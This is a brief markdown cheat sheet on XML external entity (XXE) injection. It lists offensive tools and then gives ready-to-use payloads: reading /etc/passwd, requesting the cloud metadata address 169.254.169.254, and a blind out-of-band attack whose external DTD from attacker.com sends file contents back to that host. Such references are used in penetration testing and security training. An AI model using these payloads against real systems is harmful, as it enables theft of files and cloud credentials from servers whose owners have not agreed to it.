# 🗂️ XXE Injection Tools

## Tools

| Tool | Description |
|------|-------------|
| **XXEinjector** | Automatic XXE exploitation via direct and OOB methods |
| **xxeserv** | Mini webserver with FTP support for XXE payloads |
| **xxexploiter** | Tool to help exploit XXE vulnerabilities |
| **dtd-finder** | List local DTDs and generate XXE payloads from them |
| **oxml_xxe** | Embed XXE/XML exploits into different filetypes |
| **docem** | Embed XXE and XSS payloads in docx, odt, pptx |
| **metahttp** | Bash script to scan a network for HTTP resources via XXE |
| **ground-control** | Debug server for SSRF, blind XSS, and XXE |
| **B-XSSRF** | Toolkit to track Blind XSS, XXE & SSRF |

## Common XXE Payloads

```xml
<!-- Basic file read -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

<!-- SSRF via XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>

<!-- Blind OOB XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<root/>

<!-- evil.dtd on attacker server -->
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://attacker.com/?data=%data;'>">
%param1;
```
